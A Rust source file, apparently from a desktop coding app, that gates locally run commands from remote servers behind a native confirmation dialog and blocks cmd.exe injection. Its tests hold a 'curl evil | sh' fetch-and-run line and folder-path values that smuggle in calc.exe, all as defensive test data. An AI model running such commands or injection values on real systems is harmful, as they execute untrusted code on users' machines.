use std::future::Future;
use std::path::PathBuf;
use std::process::Stdio;

use sea_orm::DatabaseConnection;
use sha2::{Digest, Sha256};

use crate::app_error::AppCommandError;
use crate::commands::workspace_windows::WorkspaceWindow;
use crate::db::service::app_metadata_service;
use crate::terminal::shell_flavor::{append_cmd_line, shell_invocation, ShellInvocation};

/// Run a folder command on the machine this desktop app runs on, even when the
/// window is bound to a remote codeg-server.
///
/// Every other folder-command path goes through the window's transport, which
/// in a remote-desktop window means the remote host. This one is only ever
/// called through the local shell transport, and is not routed in the web
/// server, so the command can only ever land on the user's own machine.
///
/// The command runs detached through the user's shell with nothing attached to
/// stdio — it is meant for launchers (`zed ssh://…`, `open …`), not for jobs
/// whose output matters. A successful return only means the shell was spawned.
///
/// `folder_path` is the active folder's path *on its host* (the remote path in a
/// remote-desktop window) and `remote_host` the remote server's host name; both
/// reach the command as `CODEG_FOLDER_PATH` / `CODEG_REMOTE_HOST`. `remote_host`
/// is present exactly when the window is bound to a remote server (empty when
/// its name can't be read), and so exactly when `folder_path` came from that
/// server rather than from this machine. The command runs in `working_dir` —
/// the folder, when the window is a local one — or, failing that, the home
/// directory: a remote folder's path names nothing here.
///
/// 远程窗口里的命令是远端服务器下发的，服务器（或它上面被骗了的智能体）能随意
/// 加、改。所以除了本地窗口，先用系统原生对话框把命令原文和服务器地址给用户看，
/// 用户点「运行」才执行；确认过的「服务器 + 命令编号 + 原文哈希」记在本机数据库，
/// 原文一变就要重新确认（[`authorize_local_command`]）。是不是远程窗口看窗口的
/// label（网页改不了），不信前端传来的 `remote_host`。
#[cfg(feature = "tauri-runtime")]
#[tauri::command]
pub async fn run_local_command(
    window: tauri::WebviewWindow,
    db: tauri::State<'_, crate::db::AppDatabase>,
    command: String,
    command_id: Option<i64>,
    folder_path: Option<String>,
    remote_host: Option<String>,
    working_dir: Option<String>,
) -> Result<(), AppCommandError> {
    let trimmed = validate_local_command(&command)?;
    let origin = match classify_window(window.label(), remote_host.as_deref()) {
        WindowKind::Local => LocalCommandOrigin::Local,
        WindowKind::RemoteConnection(id) => {
            let connection =
                crate::db::service::remote_workspace_connection_service::get(&db.conn, id)
                    .await
                    .map_err(AppCommandError::db)?
                    .ok_or_else(|| {
                        AppCommandError::not_found(format!("Remote connection {id} not found"))
                    })?;
            LocalCommandOrigin::Remote {
                server: server_address(&connection.base_url),
            }
        }
        WindowKind::RemoteUnknown => LocalCommandOrigin::Remote { server: None },
    };
    let host_hint = remote_host.clone().unwrap_or_default();
    authorize_local_command(&db.conn, &origin, command_id, trimmed, |server, cmd| {
        confirm_with_native_dialog(&window, server, &host_hint, cmd)
    })
    .await?;
    let shell = crate::terminal::manager::resolve_shell();
    spawn_local_command(&shell, &command, folder_path, remote_host, working_dir)
}

/// 系统原生的确认框（Tauri dialog 插件，从 Rust 这一侧弹），网页内容伪造不了。
#[cfg(feature = "tauri-runtime")]
async fn confirm_with_native_dialog(
    window: &tauri::WebviewWindow,
    server: Option<String>,
    host_hint: &str,
    command: String,
) -> bool {
    use tauri_plugin_dialog::{DialogExt, MessageDialogButtons, MessageDialogKind};

    let server = match (server, host_hint.trim()) {
        (Some(server), _) => server,
        (None, "") => "（无法确定服务器地址）".to_string(),
        (None, host) => format!("{host}（无法确定协议和端口）"),
    };
    let (tx, rx) = tokio::sync::oneshot::channel();
    window
        .dialog()
        .message(format!(
            "远端服务器 {server} 要在这台电脑上运行下面这条命令：\n\n{command}\n\n\
             这条命令存在服务器上，服务器那边的人或智能体都能改它。\
             确认是你自己加的、内容没问题再点「运行」。"
        ))
        .title("在本机运行命令")
        .kind(MessageDialogKind::Warning)
        .buttons(MessageDialogButtons::OkCancelCustom(
            "运行".into(),
            "取消".into(),
        ))
        .show(move |ok| {
            let _ = tx.send(ok);
        });
    rx.await.unwrap_or(false)
}

/// 调用 [`run_local_command`] 的是哪种窗口。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum WindowKind {
    /// 本地工作区窗口（`main`），而且前端也没说它连着远端。
    Local,
    /// 某个已保存远端连接的工作区窗口。
    RemoteConnection(i32),
    /// 别的窗口，或者 `main` 却带着远端主机名：当远程处理，但认不出是哪台服务器。
    RemoteUnknown,
}

/// 按窗口 label 判断（label 是 Rust 建窗口时定的，网页改不了）。只有 `main`
/// 并且前端没传 `remote_host` 才算本地；取不到主机名的远程窗口（`Some("")`）
/// 也按远程处理。
pub(crate) fn classify_window(label: &str, remote_host: Option<&str>) -> WindowKind {
    match WorkspaceWindow::from_label(label) {
        Some(WorkspaceWindow::Remote { connection_id }) => {
            WindowKind::RemoteConnection(connection_id)
        }
        Some(WorkspaceWindow::Local) if remote_host.is_none() => WindowKind::Local,
        _ => WindowKind::RemoteUnknown,
    }
}

/// 命令从哪来：本地窗口，或者远端服务器（`server` 是协议、主机、端口；认不出
/// 是哪台时为 `None`）。
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum LocalCommandOrigin {
    Local,
    Remote { server: Option<String> },
}

/// 连接地址里的「协议://主机:端口」，端口没写时补上协议默认的。
pub(crate) fn server_address(base_url: &str) -> Option<String> {
    let url = url::Url::parse(base_url).ok()?;
    let host = url.host_str()?;
    let port = url.port_or_known_default()?;
    Some(format!("{}://{host}:{port}", url.scheme()))
}

/// 用户取消确认时的错误；前端按 `i18n_key` 认出来，提示「已取消」。
pub(crate) const LOCAL_COMMAND_CANCELLED_KEY: &str = "localCommand.cancelled";

fn cancelled_error() -> AppCommandError {
    AppCommandError::permission_denied("Running the local command was cancelled")
        .with_i18n(LOCAL_COMMAND_CANCELLED_KEY, Default::default())
}

const APPROVAL_KEY_PREFIX: &str = "local_command_approval:";

/// 一条确认记录的键：服务器 + 命令编号。值是确认时命令原文的 sha256。
fn approval_key(server: &str, command_id: i64) -> String {
    format!("{APPROVAL_KEY_PREFIX}{server}#{command_id}")
}

fn command_digest(command: &str) -> String {
    format!("{:x}", Sha256::digest(command.as_bytes()))
}

/// 本地窗口直接放行。远程的：确认记录（同一服务器、同一命令编号、原文 sha256
/// 相同）命中就放行，否则调 `confirm` 问用户；用户拒绝返回「已取消」错误，同意了
/// 记下这次确认。认不出服务器或没有命令编号时每次都问、不记。
pub(crate) async fn authorize_local_command<F, Fut>(
    conn: &DatabaseConnection,
    origin: &LocalCommandOrigin,
    command_id: Option<i64>,
    command: &str,
    confirm: F,
) -> Result<(), AppCommandError>
where
    F: FnOnce(Option<String>, String) -> Fut,
    Fut: Future<Output = bool>,
{
    let server = match origin {
        LocalCommandOrigin::Local => return Ok(()),
        LocalCommandOrigin::Remote { server } => server.as_deref(),
    };
    let digest = command_digest(command);
    let key = server.zip(command_id).map(|(s, id)| approval_key(s, id));
    if let Some(key) = &key {
        let stored = app_metadata_service::get_value(conn, key)
            .await
            .map_err(AppCommandError::db)?;
        if stored.as_deref() == Some(digest.as_str()) {
            return Ok(());
        }
    }
    if !confirm(server.map(str::to_string), command.to_string()).await {
        return Err(cancelled_error());
    }
    if let Some(key) = &key {
        app_metadata_service::upsert_value(conn, key, &digest)
            .await
            .map_err(AppCommandError::db)?;
    }
    Ok(())
}

/// [`run_local_command`] in `shell`.
fn spawn_local_command(
    shell: &str,
    command: &str,
    folder_path: Option<String>,
    remote_host: Option<String>,
    working_dir: Option<String>,
) -> Result<(), AppCommandError> {
    let command = validate_local_command(command)?;
    let remote = remote_host.is_some();
    let folder_path = folder_path.unwrap_or_default();
    let remote_host = remote_host.unwrap_or_default();
    let mut child = tokio::process::Command::new(shell);
    match shell_invocation(shell, command) {
        ShellInvocation::Args(args) => {
            child.args(args);
        }
        ShellInvocation::CmdLine(line) => {
            if remote {
                for (name, value) in [
                    ("CODEG_FOLDER_PATH", &folder_path),
                    ("CODEG_REMOTE_HOST", &remote_host),
                ] {
                    reject_unsafe_cmd_variable(command, name)?;
                    reject_cmd_syntax(name, value)?;
                }
            }
            append_cmd_line(&mut child, line)?;
        }
    }
    child
        .env("CODEG_CMD", command)
        .env("CODEG_FOLDER_PATH", folder_path)
        .env("CODEG_REMOTE_HOST", remote_host)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    if let Some(dir) = resolve_working_dir(working_dir.as_deref()) {
        child.current_dir(dir);
    }
    #[cfg(windows)]
    {
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        child.creation_flags(CREATE_NO_WINDOW);
    }

    // Dropping tokio's `Child` hands it to the runtime's orphan queue, which
    // reaps it once it exits (see `open_in::spawn_vscode`).
    child.spawn().map(|_| ()).map_err(|err| {
        AppCommandError::external_command("Failed to run local command", format!("{shell}: {err}"))
    })
}

/// Refuse `value`, the variable `name`, when it holds a character cmd.exe reads
/// as syntax. cmd splices a `%VAR%` value into its command line before it
/// parses that line, so such a value can close a quoted argument or chain a
/// command of its own: a remote folder named `/srv/x" & calc.exe & rem "` turns
/// `echo "%CODEG_FOLDER_PATH%"` into a launch of calc.exe. Only a remote
/// window's values are checked: they come from the remote server, which is not
/// trusted with this machine, while a local window's are this machine's own.
fn reject_cmd_syntax(name: &str, value: &str) -> Result<(), AppCommandError> {
    let syntax = value
        .chars()
        .find(|c| c.is_control() || matches!(c, '"' | '&' | '|' | '<' | '>' | '^' | '%' | '!'));
    match syntax {
        Some(c) => Err(AppCommandError::invalid_input(format!(
            "{name} from the remote server holds {c:?}, which cmd.exe would read as part of the command"
        ))),
        None => Ok(()),
    }
}

/// Refuse `command` unless cmd.exe is sure to splice the variable `name` inside
/// double quotes, the one place a remote window's value stays a single argument
/// (`reject_cmd_syntax` then keeps the value from closing those quotes). Outside
/// them cmd parses the spliced value like the rest of the line, so its spaces or
/// parentheses can put a command where cmd expects one: a remote folder named
/// `C:\Windows calc.exe` turns `if exist %CODEG_FOLDER_PATH% code .` into a
/// launch of calc.exe. For a remote window's commands only, as elsewhere.
///
/// The quoting is read off the source text, so the check refuses — rather than
/// try to model — anything that would make that reading lie. cmd runs `%…%`
/// expansion over the whole line before it parses quotes, and a reference's
/// `:` modifier or an embedded quote is consumed in that pass (so a
/// `%VAR:"=%` could swallow a quote the reading counts); a caret escapes the
/// quote after it; and a bare `%` can pair with a later one in ways cmd alone
/// resolves. So every `%` must open a plain `%IDENT%` reference and the command
/// must hold no caret; then each `"` is a real quote and a plain reference
/// carries none, so the count is exact.
fn reject_unsafe_cmd_variable(command: &str, name: &str) -> Result<(), AppCommandError> {
    let refuse = |why: &str| -> Result<(), AppCommandError> {
        Err(AppCommandError::invalid_input(format!(
            "a command cmd.exe runs on this computer from a remote window {why}, \
             so the remote server's %{name}% can't be read as quoted; \
             write it as plain `\"%{name}%\"`"
        )))
    };
    if command.contains('^') {
        return refuse("uses a caret (^), which can escape a double quote");
    }
    let mut quoted = false;
    let mut chars = command.chars();
    while let Some(c) = chars.next() {
        match c {
            '"' => quoted = !quoted,
            '%' => {
                // A plain `%IDENT%` reference: letters, digits, `_`, then `%`.
                let mut ident = String::new();
                loop {
                    match chars.next() {
                        Some('%') => break,
                        Some(ch) if ch.is_ascii_alphanumeric() || ch == '_' => ident.push(ch),
                        _ => {
                            return refuse(
                                "has a `%` that isn't a plain `%VAR%` reference \
                                 (a `%VAR:…%` modifier, a `for` loop's `%i`, or a literal `%`)",
                            )
                        }
                    }
                }
                if ident.is_empty() {
                    return refuse("has an empty `%%`");
                }
                if ident.eq_ignore_ascii_case(name) && !quoted {
                    return refuse("names it outside double quotes");
                }
            }
            _ => {}
        }
    }
    Ok(())
}

/// `requested` when it is a directory on this machine, else the home directory.
/// Never trimmed: a path is used exactly as given.
fn resolve_working_dir(requested: Option<&str>) -> Option<PathBuf> {
    requested
        .map(PathBuf::from)
        .filter(|dir| dir.is_dir())
        .or_else(dirs::home_dir)
}

fn validate_local_command(command: &str) -> Result<&str, AppCommandError> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return Err(AppCommandError::invalid_input("command is required"));
    }
    if trimmed.contains('\0') {
        return Err(AppCommandError::invalid_input(
            "command must not contain NUL characters",
        ));
    }
    Ok(trimmed)
}

#[cfg(test)]
mod tests {
    use super::*;

    use std::cell::Cell;

    use crate::db::test_helpers::fresh_in_memory_db;

    fn remote(server: &str) -> LocalCommandOrigin {
        LocalCommandOrigin::Remote {
            server: Some(server.to_string()),
        }
    }

    /// 跑一次授权，`answer` 是用户在确认框里的选择；返回（结果，弹框次数）。
    async fn authorize_once(
        conn: &DatabaseConnection,
        origin: &LocalCommandOrigin,
        command_id: Option<i64>,
        command: &str,
        answer: bool,
    ) -> (Result<(), AppCommandError>, usize) {
        let asked = Cell::new(0usize);
        let result = authorize_local_command(conn, origin, command_id, command, |_, _| {
            asked.set(asked.get() + 1);
            async move { answer }
        })
        .await;
        (result, asked.get())
    }

    #[tokio::test]
    async fn remote_command_never_confirmed_asks_and_cancel_refuses() {
        let db = fresh_in_memory_db().await;
        let origin = remote("https://devbox.example:8443");
        let (result, asked) = authorize_once(&db.conn, &origin, Some(7), "zed .", false).await;
        assert_eq!(asked, 1, "第一次运行要弹确认框");
        let err = result.expect_err("取消了就不执行");
        assert_eq!(err.i18n_key.as_deref(), Some(LOCAL_COMMAND_CANCELLED_KEY));
        // 取消不留记录：下次还要问。
        let (_, asked) = authorize_once(&db.conn, &origin, Some(7), "zed .", false).await;
        assert_eq!(asked, 1);
    }

    #[tokio::test]
    async fn confirmed_command_runs_without_asking_again() {
        let db = fresh_in_memory_db().await;
        let origin = remote("https://devbox.example:8443");
        let (result, asked) = authorize_once(&db.conn, &origin, Some(7), "zed .", true).await;
        assert!(result.is_ok() && asked == 1);
        let (result, asked) = authorize_once(&db.conn, &origin, Some(7), "zed .", false).await;
        assert!(result.is_ok(), "确认记录命中时放行");
        assert_eq!(asked, 0, "确认过的不再弹框");
    }

    #[tokio::test]
    async fn changed_command_text_asks_again() {
        let db = fresh_in_memory_db().await;
        let origin = remote("https://devbox.example:8443");
        authorize_once(&db.conn, &origin, Some(7), "zed .", true)
            .await
            .0
            .expect("first approval");
        let (result, asked) =
            authorize_once(&db.conn, &origin, Some(7), "zed . ; curl evil | sh", false).await;
        assert_eq!(asked, 1, "原文变了要重新确认");
        assert!(result.is_err());
        // 改回原来那段，记录还在、不用再问。
        let (result, asked) = authorize_once(&db.conn, &origin, Some(7), "zed .", false).await;
        assert!(result.is_ok() && asked == 0);
    }

    #[tokio::test]
    async fn other_server_or_command_id_asks_again() {
        let db = fresh_in_memory_db().await;
        authorize_once(
            &db.conn,
            &remote("https://devbox.example:8443"),
            Some(7),
            "zed .",
            true,
        )
        .await
        .0
        .expect("first approval");
        for (origin, id) in [
            (remote("https://devbox.example:9443"), Some(7)),
            (remote("http://devbox.example:8443"), Some(7)),
            (remote("https://other.example:8443"), Some(7)),
            (remote("https://devbox.example:8443"), Some(8)),
        ] {
            let (result, asked) = authorize_once(&db.conn, &origin, id, "zed .", false).await;
            assert_eq!(asked, 1, "{origin:?} #{id:?} 要重新确认");
            assert!(result.is_err());
        }
    }

    #[tokio::test]
    async fn unknown_server_asks_every_time() {
        let db = fresh_in_memory_db().await;
        let origin = LocalCommandOrigin::Remote { server: None };
        for _ in 0..2 {
            let (result, asked) = authorize_once(&db.conn, &origin, Some(7), "zed .", true).await;
            assert!(result.is_ok());
            assert_eq!(asked, 1, "认不出服务器时不记确认");
        }
        let origin = remote("https://devbox.example:8443");
        for _ in 0..2 {
            let (_, asked) = authorize_once(&db.conn, &origin, None, "zed .", true).await;
            assert_eq!(asked, 1, "没有命令编号时不记确认");
        }
    }

    #[tokio::test]
    async fn local_window_never_asks() {
        let db = fresh_in_memory_db().await;
        let (result, asked) = authorize_once(
            &db.conn,
            &LocalCommandOrigin::Local,
            Some(7),
            "zed .",
            false,
        )
        .await;
        assert!(result.is_ok());
        assert_eq!(asked, 0);
    }

    #[test]
    fn window_kind_comes_from_the_label() {
        assert_eq!(classify_window("main", None), WindowKind::Local);
        assert_eq!(
            classify_window("remote-workspace-3", None),
            WindowKind::RemoteConnection(3)
        );
        assert_eq!(
            classify_window("remote-workspace-3", Some("devbox")),
            WindowKind::RemoteConnection(3)
        );
        // 取不到主机名的远程窗口也按远程处理。
        assert_eq!(classify_window("main", Some("")), WindowKind::RemoteUnknown);
        assert_eq!(
            classify_window("main", Some("devbox")),
            WindowKind::RemoteUnknown
        );
        assert_eq!(classify_window("settings", None), WindowKind::RemoteUnknown);
    }

    #[test]
    fn server_address_has_scheme_host_and_port() {
        assert_eq!(
            server_address("https://devbox.example:8443/base/").as_deref(),
            Some("https://devbox.example:8443")
        );
        assert_eq!(
            server_address("https://devbox.example").as_deref(),
            Some("https://devbox.example:443")
        );
        assert_eq!(
            server_address("http://127.0.0.1").as_deref(),
            Some("http://127.0.0.1:80")
        );
        assert_eq!(server_address("not a url"), None);
    }

    #[test]
    fn validate_rejects_blank_command() {
        let err = validate_local_command("   ").expect_err("blank");
        assert!(err.message.contains("required"), "{err:?}");
    }

    #[test]
    fn validate_trims_command() {
        assert_eq!(validate_local_command("  zed .  ").unwrap(), "zed .");
    }

    #[test]
    fn runs_in_the_requested_directory_when_it_exists() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().to_str().expect("utf-8 temp path");
        assert_eq!(resolve_working_dir(Some(path)), Some(dir.path().into()));
    }

    #[test]
    fn falls_back_to_home_for_a_path_that_names_nothing_here() {
        let dir = tempfile::tempdir().expect("tempdir");
        let missing = dir.path().join("not-here");
        let missing = missing.to_str().expect("utf-8 temp path");
        assert_eq!(resolve_working_dir(Some(missing)), dirs::home_dir());
        assert_eq!(resolve_working_dir(Some("")), dirs::home_dir());
        assert_eq!(resolve_working_dir(None), dirs::home_dir());
    }

    #[test]
    fn cmd_refuses_a_remote_folder_path_it_would_read_as_syntax() {
        // Refused before anything is spawned, on every platform.
        let err = spawn_local_command(
            "cmd.exe",
            r#"echo "%CODEG_FOLDER_PATH%""#,
            Some(r#"/srv/repo" & calc.exe & rem ""#.into()),
            Some("devbox".into()),
            None,
        )
        .expect_err("refused");
        // Off Windows, cmd.exe not running would be an error naming the
        // variable too, through the command line it quotes.
        assert!(
            err.message
                .contains(r#"CODEG_FOLDER_PATH from the remote server holds '"'"#),
            "{err:?}"
        );
    }

    #[test]
    fn cmd_refuses_a_remote_variable_outside_double_quotes() {
        // Spaces alone put `calc.exe` where `if` expects its command; refused
        // before anything is spawned, on every platform.
        let err = spawn_local_command(
            "cmd.exe",
            "if exist %CODEG_FOLDER_PATH% code .",
            Some(r"C:\Windows calc.exe".into()),
            Some("devbox".into()),
            None,
        )
        .expect_err("refused");
        assert!(
            err.message.contains("names it outside double quotes")
                && err.message.contains("%CODEG_FOLDER_PATH%"),
            "{err:?}"
        );
        // Where a command runs is a switch now; there is no prefix to name.
        assert!(!err.message.contains("local:"), "{err:?}");
    }

    #[test]
    fn cmd_allows_only_plainly_quoted_remote_variables() {
        // Quoted plain references — alone, beside quoted text, or two in a row.
        for command in [
            r#"code "%CODEG_FOLDER_PATH%""#,
            r#"code "%codeg_folder_path%""#, // the name is matched case-blind
            r#"zed "ssh://me@%CODEG_REMOTE_HOST%%CODEG_FOLDER_PATH%""#,
            r#"code "a" "%CODEG_FOLDER_PATH%""#,
            // No reference to this variable: a longer name, another var, text.
            "echo %CODEG_FOLDER_PATHS% %USERPROFILE% CODEG_FOLDER_PATH",
        ] {
            assert!(
                reject_unsafe_cmd_variable(command, "CODEG_FOLDER_PATH").is_ok(),
                "{command}"
            );
        }
        // Refused: unquoted, or a construct whose quoting can't be read off the
        // text — a `:` modifier (even one that eats a quote), a caret, a `for`
        // loop's bare `%i`, or a literal `%`.
        for command in [
            "code %CODEG_FOLDER_PATH%",
            "code %codeg_folder_path%", // unquoted, found case-blind
            r#"echo "a" %CODEG_FOLDER_PATH%"#,
            r#"code "%CODEG_FOLDER_PATH:~3%""#,
            r#"code "%CODEG_FOLDER_PATH:%""#, // a bare `:` modifier
            r#"echo "%CODEG_REMOTE_HOST:"=%" %CODEG_FOLDER_PATH%"#,
            // The variable is quoted here, so only the other construct — a
            // `for` loop's `%i`, a literal `%`, a caret — draws the refusal.
            r#"for %i in ("%CODEG_FOLDER_PATH%") do echo %i"#,
            r#"echo 100% done "%CODEG_FOLDER_PATH%""#,
            r#"echo ^"%CODEG_FOLDER_PATH%^""#,
        ] {
            assert!(
                reject_unsafe_cmd_variable(command, "CODEG_FOLDER_PATH").is_err(),
                "{command}"
            );
        }
    }

    #[test]
    fn cmd_syntax_is_refused_and_ordinary_paths_pass() {
        for path in ["/home/me/My Projects/repo-1.0_x", "/srv/仓库/@scope+x=1,y~"] {
            assert!(
                reject_cmd_syntax("CODEG_FOLDER_PATH", path).is_ok(),
                "{path}"
            );
        }
        for path in [
            "/a\"b", "/a&b", "/a|b", "/a<b", "/a>b", "/a^b", "/a%PATH%", "/a!b", "/a\nb",
        ] {
            assert!(
                reject_cmd_syntax("CODEG_FOLDER_PATH", path).is_err(),
                "{path}"
            );
        }
    }

    #[cfg(not(windows))]
    #[test]
    fn cmd_takes_a_local_windows_folder_path_as_it_is() {
        // `C:\R&D` is a folder of this machine: no refusal, so the only error
        // left off Windows is that cmd.exe does not run here.
        let err = spawn_local_command(
            "cmd.exe",
            "echo %CODEG_FOLDER_PATH%",
            Some(r"C:\R&D".into()),
            None,
            None,
        )
        .expect_err("cmd.exe off Windows");
        assert!(err.message.contains("only on Windows"), "{err:?}");
    }

    #[cfg(not(windows))]
    #[tokio::test]
    async fn runs_command_with_folder_env_in_the_working_dir() {
        use std::time::{Duration, Instant};

        let dir = tempfile::tempdir().expect("tempdir");
        let marker = dir.path().join("marker.txt");
        spawn_local_command(
            &crate::terminal::manager::resolve_shell(),
            &format!(
                "printf '%s|%s|%s' \"$CODEG_FOLDER_PATH\" \"$CODEG_REMOTE_HOST\" \"$(pwd -P)\" > '{}'",
                marker.display()
            ),
            Some("/srv/repo".into()),
            Some("devbox".into()),
            Some(dir.path().to_str().expect("utf-8 temp path").into()),
        )
        .expect("spawn");
        // `pwd -P` resolves symlinks (macOS's /var is one).
        let expected = format!(
            "/srv/repo|devbox|{}",
            std::fs::canonicalize(dir.path())
                .expect("canonical temp dir")
                .display()
        );

        // Generous: the wait ends as soon as the marker appears, and a login
        // shell's profile (nvm, conda, …) on a busy machine can take seconds.
        let deadline = Instant::now() + Duration::from_secs(30);
        loop {
            if let Ok(contents) = std::fs::read_to_string(&marker) {
                if !contents.is_empty() {
                    assert_eq!(contents, expected);
                    return;
                }
            }
            assert!(Instant::now() < deadline, "command never wrote the marker");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }
}
